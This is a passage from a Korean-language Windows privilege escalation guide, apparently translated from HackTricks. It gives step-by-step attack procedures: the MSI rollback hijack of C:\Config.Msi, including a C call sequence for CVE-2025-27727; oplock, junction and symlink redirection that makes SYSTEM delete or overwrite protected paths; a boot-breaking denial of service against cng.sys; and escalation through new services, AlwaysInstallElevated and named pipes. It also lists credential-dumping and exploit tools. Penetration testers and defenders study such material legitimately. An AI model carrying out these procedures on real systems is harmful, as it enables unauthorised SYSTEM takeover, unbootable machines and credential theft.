이 공격은 기본적으로 Windows Installer의 롤백 기능을 악용해 제거 과정에서 정상 파일을 악성 파일로 바꿉니다. 이를 위해 공격자는 **악성 MSI 설치 프로그램**을 만들어 `C:\Config.Msi` 폴더를 탈취해야 합니다. 이 폴더는 이후 Windows Installer가 다른 MSI 패키지를 제거할 때 롤백 파일을 저장하는 데 사용되며, 롤백 파일을 수정해 악성 페이로드를 포함시킬 수 있습니다.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Windows Installer COM 정리 경로 삽입(CVE-2025-27727)

권한이 낮은 클라이언트는 `CMsiConfigurationManager` COM 개체(CLSID/IID `{000C101C-0000-0000-C000-000000000046}`)를 통해 SYSTEM 권한의 `msiexec.exe` 서비스에 접근할 수 있습니다. 리버스 엔지니어링을 통해 관련 `IMsiServer` 호출이 vtable 오프셋 `0xA0`의 `MsiBeginTransactionW`, 오프셋 `0xC8`의 `SetEEUIDirectoryAndFilter`, 오프셋 `0x50`의 `CleanupTempPackages`임을 확인했습니다. 이러한 이름과 오프셋은 리버스 엔지니어링을 통해 확인한 것으로, 빌드마다 다를 수 있습니다.<sup>[[41]](#references)</sup>

관리자가 아닌 사용자의 경우, `SetEEUIDirectoryAndFilter`는 제공된 경로를 `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS`, `FILE_FLAG_OPEN_REPARSE_POINT` 플래그와 함께 여는 동안에만 호출자를 가장합니다. 이는 호출자에게 디렉터리를 삭제할 권한이 있음을 입증하고 재분석 지점을 따라가는 것을 방지하지만, 확인한 파일 객체를 이후 정리 작업에 연결하지는 **않으며** , Windows Installer가 해당 객체를 만들었다는 사실도 입증하지 않습니다.<sup>[[41]](#references)</sup>

`MsiBeginTransactionW` 이후 `SetEEUIDirectoryAndFilter`는 호출자의 필터 인수와 관계없이 해당 경로를 폴더로 예약합니다. 서비스는 `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages` 아래에 이름이 지정된 `REG_DWORD` 값을 기록합니다. 값 이름은 호출자가 제어하는 경로이고 데이터 `0x00000002`는 폴더 플래그입니다. 이어서 `CleanupTempPackages(NULL, FALSE)`가 정리 작업에 바로 진입합니다. 상승된 권한으로 실행되는 작업자는 레지스트리 값을 열거하고, 경로의 출처를 확인하지 않은 채 폴더 항목을 재귀적으로 처리하는 `FDeleteFolder`에 전달합니다. 일반적인 삭제가 실패하면 코드가 `LockdownPath`도 호출하고 파일 특성을 지운 뒤 다시 시도합니다.<sup>[[41]](#references)</sup>

`msi.dll`에서 복원한 최소 호출 순서는 다음과 같습니다.<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

유용한 원시 기능은 정션 리디렉션이 아니라 경로 재사용입니다. 공격자가 만든 `C:\Config.Msi`를 등록하고 제거한 다음, Windows Installer가 나중에 보호된 롤백 데이터와 함께 같은 경로명을 다시 만들도록 합니다. 정리 작업은 오래된 `TempPackages` 이름을 신뢰해 새 디렉터리를 SYSTEM 권한으로 삭제합니다. 재분석 지점이 필요하지 않으므로, 이는 `FILE_FLAG_OPEN_REPARSE_POINT`가 의도한 경계와 리디렉션 신뢰 완화 조치를 우회합니다.<sup>[[41]](#references)</sup>

이 삭제 원시 기능은 아래 롤백 공격 체인에 들어맞습니다. 별도의 `Installer\Folders` 레코드는 보존하고, 보호된 `C:\Config.Msi`를 삭제한 다음 NULL DACL로 다시 만들고, 설치 프로그램이 DACL을 강화하기 전에 `WRITE_DAC` 권한이 부여된 핸들을 보유합니다. 미리 열어 둔 핸들을 사용하면 `NtSetSecurityObject`로 허용적인 DACL을 복원할 수 있으며, 그 후 롤백이 재개되기 전에 생성된 `.rbs`를 교체할 수 있습니다.<sup>[[41]](#references)</sup>

Microsoft는 새 기능 게이트가 활성화된 경우 `CMsiTransaction::SetEEUIDirectoryAndFilter`가 `ScheduleFileOrFolderDelete`를 호출하지 못하게 하여 이 경로를 차단했습니다. COM 호출은 여전히 성공을 반환할 수 있지만, 더 이상 공격자가 제어하는 경로를 `TempPackages`에 넣지 않습니다. 메서드가 성공적으로 반환되는지를 패치 여부 확인에 사용하는 대신 2025년 4월 Windows 보안 업데이트를 적용하세요.<sup>[[41]](#references)[[42]](#references)</sup>

요약된 기법은 다음과 같습니다:

1. **1단계 – 하이재킹 준비(`C:\Config.Msi`는 비워 둠)**

- 1단계: MSI 설치
    - 쓰기 가능한 폴더(`TARGETDIR`)에 무해한 파일(예: `dummy.txt`)을 설치하는 `.msi`를 만듭니다.
    - 설치 프로그램을 **"UAC 준수"** 로 표시하여 **관리자가 아닌 사용자**도 실행할 수 있게 합니다.
    - 설치 후에도 파일에 대한 **핸들**을 계속 열어 둡니다.

- 2단계: 제거 시작
    - 같은 `.msi`를 제거합니다.
    - 제거 프로세스가 파일을 `C:\Config.Msi`로 이동하고 `.rbf` 파일(롤백 백업)로 이름을 바꾸기 시작합니다.
    - **열린 파일 핸들을 폴링**하는 데 `GetFinalPathNameByHandle`을 사용하여 파일이 `C:\Config.Msi\<random>.rbf` 상태가 되는지 감지합니다.

- 3단계: 사용자 지정 동기화
    - `.msi`에는 다음을 수행하는 **사용자 지정 제거 작업(`SyncOnRbfWritten`)** 이 포함되어 있습니다.
        - `.rbf`가 기록되면 신호를 보냅니다.
        - 그런 다음 제거를 계속하기 전에 다른 이벤트를 **기다립니다** .

- 4단계: `.rbf` 삭제 차단
    - 신호를 받으면 `FILE_SHARE_DELETE` 없이 **`.rbf` 파일을 엽니다** . 이렇게 하면 파일이 **삭제되지 않습니다**.
    - 그런 다음 제거가 완료될 수 있도록 **응답 신호를 보냅니다** .
    - Windows Installer가 `.rbf`를 삭제하지 못하고, 모든 내용을 삭제할 수 없으므로 **`C:\Config.Msi`가 제거되지 않습니다**.

- 5단계: `.rbf` 수동 삭제
    - 사용자(공격자)가 `.rbf` 파일을 수동으로 삭제합니다.
    - 이제 **`C:\Config.Msi`가 비어 있어** 하이재킹할 준비가 되었습니다.

> 이 시점에서 **SYSTEM 수준의 임의 폴더 삭제 취약점을 트리거하여** `C:\Config.Msi`를 삭제합니다.

2. **2단계 – 롤백 스크립트를 악성 스크립트로 바꾸기**

- 6단계: 약한 ACL로 `C:\Config.Msi` 다시 만들기
    - 직접 `C:\Config.Msi` 폴더를 다시 만듭니다.
    - **취약한 DACL** (예: Everyone:F)을 설정하고 `WRITE_DAC` 권한으로 핸들을 **열어 둡니다** .

- 7단계: 다른 설치 실행
    - 다음 설정으로 `.msi`를 다시 설치합니다.
        - `TARGETDIR`: 쓰기 가능한 위치.
        - `ERROROUT`: 강제 실패를 유발하는 변수.
    - 이 설치는 `.rbs`와 `.rbf`를 읽는 **롤백**을 다시 트리거하는 데 사용됩니다.

- 8단계: `.rbs` 모니터링
    - `ReadDirectoryChangesW`를 사용해 새 `.rbs` 파일이 나타날 때까지 `C:\Config.Msi`를 모니터링합니다.
    - 파일 이름을 캡처합니다.

- 9단계: 롤백 전 동기화
    - `.msi`에는 다음을 수행하는 **사용자 지정 설치 작업(`SyncBeforeRollback`)** 이 포함되어 있습니다.
        - `.rbs` 파일이 생성되면 이벤트를 알립니다.
        - 그런 다음 계속 진행하기 전에 **대기합니다** .

- 10단계: 취약한 ACL 재적용
    - `.rbs created` 이벤트를 받은 후:
        - Windows Installer가 `C:\Config.Msi`에 **강력한 ACL을 다시 적용합니다** .
        - 하지만 여전히 `WRITE_DAC` 권한이 있는 핸들을 보유하고 있으므로 **취약한 ACL을 다시 적용할 수 있습니다** .

> ACL은 **핸들이 열릴 때만 적용되므로**, 여전히 폴더에 쓸 수 있습니다.

- 11단계: 가짜 `.rbs` 및 `.rbf` 파일 배치
    - `.rbs` 파일을 다음을 지시하는 **가짜 롤백 스크립트**로 덮어씁니다. Windows에 다음을 지시합니다:
        - `.rbf` 파일(악성 DLL)을 **권한이 높은 위치** (예: `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`)에 복원합니다.
    - **SYSTEM 수준의 악성 페이로드 DLL**을 포함하는 가짜 `.rbf` 파일을 배치합니다.

- 12단계: 롤백 트리거
    - 동기화 이벤트를 알려 설치 프로그램이 다시 실행되도록 합니다.
    - **유형 19 사용자 지정 작업(`ErrorOut`)** 은 알려진 시점에 **설치를 의도적으로 실패하도록** 구성되어 있습니다.
    - 이로 인해 **롤백이 시작됩니다**.

- 13단계: SYSTEM이 DLL 설치
    - Windows Installer가 다음을 수행합니다.
        - 악성 `.rbs` 파일을 읽습니다.
        - `.rbf` DLL을 대상 위치에 복사합니다.
    - 이제 **SYSTEM이 로드하는 경로에 악성 DLL이 위치하게 됩니다**.

- 마지막 단계: SYSTEM 코드 실행
    - 탈취한 DLL을 로드하는 신뢰할 수 있는 **자동 상승 바이너리** (예: `osk.exe`)를 실행합니다.
    - **성공**: 코드가 **SYSTEM 권한으로** 실행됩니다.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>임의 파일 삭제/이동/이름 변경에서 SYSTEM 권한 상승까지

주요 MSI 롤백 기법(앞의 기법)은 **폴더 전체** (예: `C:\Config.Msi`)를 삭제할 수 있다고 가정합니다. 하지만 취약점으로 **임의 파일 삭제**만 가능한 경우라면 어떻게 해야 할까요?

**NTFS 내부 구조**를 악용할 수 있습니다. 모든 폴더에는 다음과 같은 숨겨진 대체 데이터 스트림이 있습니다.

```
C:\SomeFolder::$INDEX_ALLOCATION
```

이 스트림은 폴더의 **인덱스 메타데이터**를 저장합니다.

따라서 폴더의 **`::$INDEX_ALLOCATION` 스트림을 삭제하면** , NTFS가 파일 시스템에서 **폴더 전체를 제거합니다** .

다음과 같은 표준 파일 삭제 API를 사용하면 됩니다.
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> *파일* 삭제 API를 호출하더라도 **폴더 자체가 삭제됩니다**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>폴더 내용 삭제에서 SYSTEM 권한 상승까지
사용 중인 프리미티브가 임의의 파일/폴더를 삭제할 수는 없지만 **공격자가 제어하는 폴더의 내용은 삭제할 수 있다면** 어떻게 해야 할까요?

1. 1단계: 미끼 폴더와 파일 설정
- 생성: `C:\temp\folder1`
- 그 안에 생성: `C:\temp\folder1\file1.txt`

2. 2단계: `file1.txt`에 **oplock** 설정
- 권한이 높은 프로세스가 `file1.txt`를 삭제하려고 하면 oplock이 **실행을 일시 중지합니다** .

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. 3단계: SYSTEM 프로세스 트리거(예: `SilentCleanup`)
- 이 프로세스는 폴더(예: `%TEMP%`)를 검색하고 그 안의 내용을 삭제하려고 합니다.
- 프로세스가 `file1.txt`에 도달하면 **oplock이 트리거되어** 콜백으로 제어가 넘어갑니다.

4. 4단계: oplock 콜백 안에서 삭제 방향 바꾸기

- 옵션 A: `file1.txt`를 다른 곳으로 이동
    - 이렇게 하면 oplock을 해제하지 않고 `folder1`을 비울 수 있습니다.
    - `file1.txt`를 직접 삭제하지 마세요. oplock이 너무 일찍 해제됩니다.

- 옵션 B: `folder1`을 **정션**으로 변환:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- 옵션 C: `\RPC Control`에 **심볼릭 링크** 만들기:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> 이렇게 하면 폴더 메타데이터를 저장하는 NTFS 내부 스트림을 대상으로 하므로, 이를 삭제하면 폴더가 삭제됩니다.

5. 5단계: oplock 해제
- SYSTEM 프로세스가 계속 진행되어 `file1.txt`을 삭제하려고 합니다.
- 하지만 이제 정션과 심볼릭 링크 때문에 실제로는 다음 항목이 삭제됩니다:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**결과**: SYSTEM이 `C:\Config.Msi`를 삭제합니다.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>임의 폴더 생성에서 영구적인 서비스 거부 공격까지

**SYSTEM/관리자 권한으로 임의의 폴더를 만들 수 있게 해 주는** 원시 기능을 악용합니다. **파일을 쓸 수 없거나** **취약한 권한을 설정할 수 없는** 경우에도 가능합니다.

**파일이 아닌 폴더**를 **중요한 Windows 드라이버**의 이름으로 만듭니다. 예:
```
C:\Windows\System32\cng.sys
```

- 이 경로는 일반적으로 커널 모드 드라이버 `cng.sys`에 해당합니다.
- 이 경로에 **미리 폴더를 만들어 두면**, Windows가 부팅 시 실제 드라이버를 로드하지 못합니다.
- 그러면 Windows는 부팅 중에 `cng.sys`를 로드하려고 합니다.
- 폴더를 발견한 Windows는 **실제 드라이버를 확인하지 못하고** **충돌하거나 부팅을 중단합니다**.
- **대체 방법도** 없고, 외부에서 개입하지 않는 한(예: 부팅 복구 또는 디스크 액세스) **복구할 방법도 없습니다** .

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>권한 있는 로그/백업 경로와 OM 심볼릭 링크를 이용해 임의 파일 덮어쓰기 및 부팅 서비스 거부 공격 수행

**권한 있는 서비스**가 **쓰기 가능한 구성 파일**에서 읽어 온 경로에 로그/내보내기 파일을 기록하는 경우, **Object Manager 심볼릭 링크 + NTFS 탑재 지점**을 사용해 해당 경로를 리디렉션하면 권한 있는 쓰기 작업을 임의의 파일 덮어쓰기로 바꿀 수 있습니다(**SeCreateSymbolicLinkPrivilege 없이도** ).<sup>[[15]](#references)</sup>

**요구 사항**
- 대상 경로가 저장된 구성 파일을 공격자가 쓸 수 있어야 합니다(예: `%ProgramData%\...\.ini`).
- `\RPC Control`에 대한 탑재 지점과 OM 파일 심볼릭 링크를 만들 수 있어야 합니다(James Forshaw의 [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- 해당 경로에 쓰는 권한 있는 작업(로그, 내보내기, 보고서).

**공격 흐름 예시**
1. 구성 파일을 읽어 권한 있는 로그의 대상 경로를 확인합니다. 예: `C:\ProgramData\ICONICS\IcoSetup64.ini`의 `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt`.
2. 관리자 권한 없이 경로 리디렉션:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. 권한이 있는 구성 요소가 로그를 기록할 때까지 기다립니다(예: 관리자가 "테스트 SMS 보내기" 실행). 이제 기록 내용은 `C:\Windows\System32\cng.sys`에 저장됩니다.
4. 덮어쓴 대상(hex/PE 파서)을 검사해 손상 여부를 확인합니다. 재부팅하면 Windows가 변조된 드라이버 경로를 로드하게 되어 → **부팅 루프 서비스 거부(DoS)** 가 발생합니다. 이는 권한 있는 서비스가 쓰기 작업을 위해 열 파일이라면 보호된 파일 모두에 적용할 수 있습니다.

> `cng.sys`는 일반적으로 `C:\Windows\System32\drivers\cng.sys`에서 로드되지만, `C:\Windows\System32\cng.sys`에 복사본이 있으면 그 파일을 먼저 시도할 수 있으므로 손상된 데이터를 이용한 안정적인 DoS 유발 지점이 될 수 있습니다.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**높은 무결성 수준에서 SYSTEM으로**

### <span class="translation-source-anchor" id="new-service"></span>**새 서비스**

이미 높은 무결성 수준의 프로세스를 실행 중이라면, **SYSTEM으로 가는 경로**는 새 서비스를 **만들고 실행하는 것**만으로도 쉽게 확보할 수 있습니다:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> 서비스 바이너리를 만들 때는 유효한 서비스인지 확인하거나, 유효한 서비스가 아니면 20초 후 종료되므로 바이너리가 필요한 작업을 빠르게 수행하도록 하세요.

### AlwaysInstallElevated

High Integrity 프로세스에서 **AlwaysInstallElevated 레지스트리 항목을 활성화**한 다음 _**.msi**_ 래퍼를 사용해 리버스 셸을 **설치**해 볼 수 있습니다.\
[관련 레지스트리 키와 _.msi_ 패키지 설치 방법에 대한 자세한 정보는 여기에서 확인할 수 있습니다.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>높은 무결성 수준 + SeImpersonate 권한에서 SYSTEM으로

**여기에서** [**코드를 찾을 수 있습니다**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>SeDebug + SeImpersonate에서 전체 토큰 권한으로

해당 토큰 권한이 있다면(대개 이미 High Integrity인 프로세스에서 찾을 수 있습니다), SeDebug 권한으로 (보호된 프로세스를 제외한) **거의 모든 프로세스를 열고** , 프로세스의 **토큰을 복사한 뒤** , 해당 토큰으로 **임의의 프로세스를 만들** 수 있습니다.\
이 기법을 사용할 때는 보통 **모든 토큰 권한을 가진 SYSTEM 실행 프로세스를 선택합니다** (_네, 모든 토큰 권한을 가진 것은 아닌 SYSTEM 프로세스도 찾을 수 있습니다_).\
**제안된 기법을 실행하는 코드 예시는** [**여기에서 확인할 수 있습니다**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**명명된 파이프**

이 기법은 meterpreter가 `getsystem`에서 권한을 상승시키는 데 사용됩니다. 이 기법은 **파이프를 만든 다음 서비스를 생성하거나 악용해 해당 파이프에 쓰도록 하는 것**입니다. 그러면 **서버**는 **`SeImpersonate`** 권한을 사용해 파이프를 생성했으므로 파이프 클라이언트(서비스)의 **토큰을 가장**하여 SYSTEM 권한을 획득할 수 있습니다.\
명명된 파이프에 대해 [**자세히 알아보려면 여기를 읽어보세요**](#named-pipe-client-impersonation).\
명명된 파이프를 사용해 높은 무결성 수준에서 System으로 권한을 상승하는 [**방법의 예를 읽어보려면 여기를 읽어보세요**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>DLL 하이재킹

**DLL을 하이재킹**하여 **로드 중인** **프로세스**가 **SYSTEM** 권한으로 실행되도록 만들 수 있다면, 해당 권한으로 임의의 코드를 실행할 수 있습니다. 따라서 DLL 하이재킹도 이러한 유형의 권한 상승에 유용하며, 높은 무결성 프로세스에서는 DLL을 로드하는 데 사용되는 폴더에 **쓰기 권한**이 있으므로 **훨씬 더 쉽게 수행할 수 있습니다** .\
**할 수 있습니다** [**여기에서 DLL 하이재킹에 대해 자세히 알아보세요**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Administrator 또는 Network Service에서 System으로**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>LOCAL SERVICE 또는 NETWORK SERVICE에서 전체 권한으로

**읽기:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>추가 도움말

[정적 impacket 바이너리](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>유용한 도구

**Windows 로컬 권한 상승 경로를 찾는 데 가장 유용한 도구:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PowerShell**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- 잘못된 구성과 민감한 파일을 확인합니다(**[**여기에서 확인**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**). 감지되었습니다.**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- 몇 가지 잘못된 구성 여부를 확인하고 정보를 수집하세요(**[**여기에서 확인**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)).\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- 잘못된 구성을 확인합니다**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- PuTTY, WinSCP, SuperPuTTY, FileZilla 및 RDP의 저장된 세션 정보를 추출합니다. 로컬에서 -Thorough 옵션을 사용하세요.**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- 자격 증명 관리자에서 자격 증명을 추출합니다. 감지되었습니다.**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- 수집한 비밀번호를 도메인 전체에 대입**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- Inveigh는 PowerShell 기반 ADIDNS/LLMNR/mDNS 스푸퍼이자 중간자 공격 도구입니다.**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Windows 권한 상승을 위한 기본 열거**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- 알려진 권한 상승 취약점을 검색합니다(Watson 사용으로 더 이상 권장되지 않음)\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- 로컬 검사 **(관리자 권한 필요)**

**실행 파일**

[**Watson**](https://github.com/rasta-mouse/Watson) -- 알려진 권한 상승 취약점을 검색합니다(VisualStudio를 사용해 컴파일해야 함) ([**미리 컴파일된 버전**](https://github.com/carlospolop/winPE/tree/master/binaries/watson))\
[**SeatBelt**](https://github.com/GhostPack/Seatbelt) -- 잘못된 구성 설정을 검색하는 호스트를 열거합니다(권한 상승 도구라기보다는 정보 수집 도구에 가까움) (컴파일해야 함) ([**미리 컴파일된 버전**](https://github.com/carlospolop/winPE/tree/master/binaries/seatbelt))\
[**LaZagne**](https://github.com/AlessandroZ/LaZagne) **-- 다양한 소프트웨어에서 자격 증명을 추출합니다(GitHub에 미리 컴파일된 exe 파일 제공)**\
[**SharpUP**](https://github.com/GhostPack/SharpUp) **-- PowerUp을 C#으로 포팅한 도구**\
[~~**Beroot**~~](https://github.com/AlessandroZ/BeRoot) **~~**~~ -- 잘못된 구성을 검사합니다(GitHub에 미리 컴파일된 실행 파일 제공). 권장하지 않습니다. Win10에서는 제대로 작동하지 않습니다.\
[~~**Windows-Privesc-Check**~~](https://github.com/pentestmonkey/windows-privesc-check) -- 가능한 잘못된 구성 확인(python으로 만든 exe). 권장하지 않습니다. Win10에서는 제대로 작동하지 않습니다.

**배치 파일**

[**winPEASbat** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)-- 이 게시물을 바탕으로 만든 도구입니다(제대로 작동하는 데 accesschk가 필요하지 않지만, 사용할 수는 있습니다).

**로컬**

[**Windows-Exploit-Suggester**](https://github.com/GDSSecurity/Windows-Exploit-Suggester) -- **systeminfo** 출력을 읽고 작동하는 익스플로잇을 추천합니다(로컬 Python)\
[**Windows Exploit Suggester Next Generation**](https://github.com/bitsadmin/wesng) -- **systeminfo** 출력을 읽고 작동하는 익스플로잇을 추천합니다(로컬 Python)

**미터프리터**

_multi/recon/local_exploit_suggestor_

올바른 버전의 .NET을 사용해 프로젝트를 컴파일해야 합니다([여기 참조](https://rastamouse.me/2018/09/a-lesson-in-.net-framework-versions/)). 피해자 호스트에 설치된 .NET 버전을 확인하려면 다음을 실행하면 됩니다:

```
C:\Windows\microsoft.net\framework\v4.0.30319\MSBuild.exe -version #Compile the code with the version given in "Build Engine version" line
```





## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Windows 권한 상승의 기초](http://www.fuzzysecurity.com/tutorials/16.html)
- [2] [취약한 폴더 권한을 악용해 권한 상승하기](http://www.greyhathacker.net/?p=738)
- [3] [Windows 권한 상승 - 치트 시트](http://it-ovid.blogspot.com/2012/02/windows-privilege-escalation.html)
- [4] [lpeworkshop - Windows / Linux 로컬 권한 상승 워크숍](https://github.com/sagishahar/lpeworkshop)
- [5] [DerbyCon 3.0 - Windows 공격: AT가 새로운 대세다 (Rob Fuller 및 Chris Gates)](https://www.youtube.com/watch?v=_8xJaaQlpBo)
- [6] [권한 상승 - Windows - OSCP 종합 가이드](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html)
- [7] [Windows - 권한 상승 - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [8] [Windows 권한 상승 가이드](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- [9] [Windows 권한 상승 체크리스트](https://github.com/netbiosX/Checklists/blob/master/Windows-Privilege-Escalation.md)
- [10] [Windows 권한 상승](https://github.com/frizb/Windows-Privilege-Escalation)
- [11] [침투 테스터를 위한 Windows 권한 상승 기법](https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/)
- [12] [0xdf – HTB/VulnLab JobTwo: SMTP를 통한 Word VBA 매크로 피싱 → hMailServer 자격 증명 복호화 → Veeam CVE-2023-27532를 이용한 SYSTEM 권한 획득](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [13] [HTB Reaper: 포맷 문자열 정보 유출 + 스택 BOF → VirtualAlloc ROP(RCE) 및 커널 토큰 탈취](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [14] [Check Point Research – 실버 폭스 추적: 커널 그림자 속 숨바꼭질](https://research.checkpoint.com/2025/silver-fox-apt-vulnerable-drivers/)
- [15] [Unit 42 – SCADA 시스템에 존재하는 권한 파일 시스템 취약점](https://unit42.paloaltonetworks.com/iconics-suite-cve-2025-0921/)
- [16] [심볼릭 링크 테스트 도구 – CreateSymlink 사용법](https://github.com/googleprojectzero/symboliclink-testing-tools/blob/main/CreateSymlink/CreateSymlink_readme.txt)
- [17] [과거로의 링크. Windows에서 심볼릭 링크 악용하기](https://infocon.org/cons/SyScan/SyScan%202015%20Singapore/SyScan%202015%20Singapore%20presentations/SyScan15%20James%20Forshaw%20-%20A%20Link%20to%20the%20Past.pdf)
- [18] [RegPwn이여, 편히 잠들라 – MDSec](https://www.mdsec.co.uk/2026/03/rip-regpwn/)
- [19] [RegPwn BOF (Cobalt Strike BOF 포트)](https://github.com/Flangvik/RegPwnBOF)
- [20] [ZDI - Node.js 신뢰의 함정: Windows에서 위험한 모듈 확인](https://www.thezdi.com/blog/2026/4/8/nodejs-trust-falls-dangerous-module-resolution-on-windows)
- [21] [Node.js 모듈: `node_modules` 폴더에서 로드하기](https://nodejs.org/api/modules.html#loading-from-node_modules-folders)
- [22] [npm package.json: `optionalDependencies`](https://docs.npmjs.com/cli/v11/configuring-npm/package-json#optionaldependencies)
- [23] [프로세스 모니터(Procmon)](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)
- [24] [Trail of Bits - C/C++ 체크리스트 과제 풀이](https://blog.trailofbits.com/2026/05/05/c/c-checklist-challenges-solved/)
- [25] [Microsoft Learn - RtlQueryRegistryValues 함수](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-rtlqueryregistryvalues)
- [26] [PowerShell 갤러리 - NtObjectManager](https://www.powershellgallery.com/packages/NtObjectManager/2.0.1)
- [27] [보안 영역 - CVE-2026-36213](https://github.com/sec-zone/CVE-2026-36213)
- [28] [sec-zone - 서비스 바이너리 하이재킹](https://github.com/sec-zone/Hijack-service-binaries)
- [29] [Microslop과 함께한 Pwn2Own: Windows 권한 상승을 위한 CLDFLT와 DirectX 커널 경쟁 조건 연쇄 악용](https://dungnm.hashnode.dev/pwn2own-with-microslop)
- [30] [모든 것을 지배하는 하나의 I/O 링: Windows 11에서 완전한 읽기/쓰기 익스플로잇 프리미티브](https://windows-internals.com/one-i-o-ring-to-rule-them-all-a-full-read-write-exploit-primitive-on-windows-11/)
- [31] [임의 파일 삭제를 악용한 권한 상승 및 그 밖의 유용한 기법](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks)
- [32] [thezdi/PoC - FilesystemEoPs 익스플로잇 코드](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)
- [33] [GoSecure – WSUS 공격 2부: CVE-2020-1013, Windows 10 로컬 권한 상승 1데이 취약점](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/)
- [34] [Windows 7: 자격 증명 관리자와 Windows 자격 증명 보관소 살펴보기](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)
- [35] [jas502n - CVE-2019-1388 개념 증명](https://github.com/jas502n/CVE-2019-1388)
- [36] [research.nccgroup.com - Kerberos 리소스 기반 제한 위임: 이미지 변경이 권한 상승으로 이어질 때](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation)
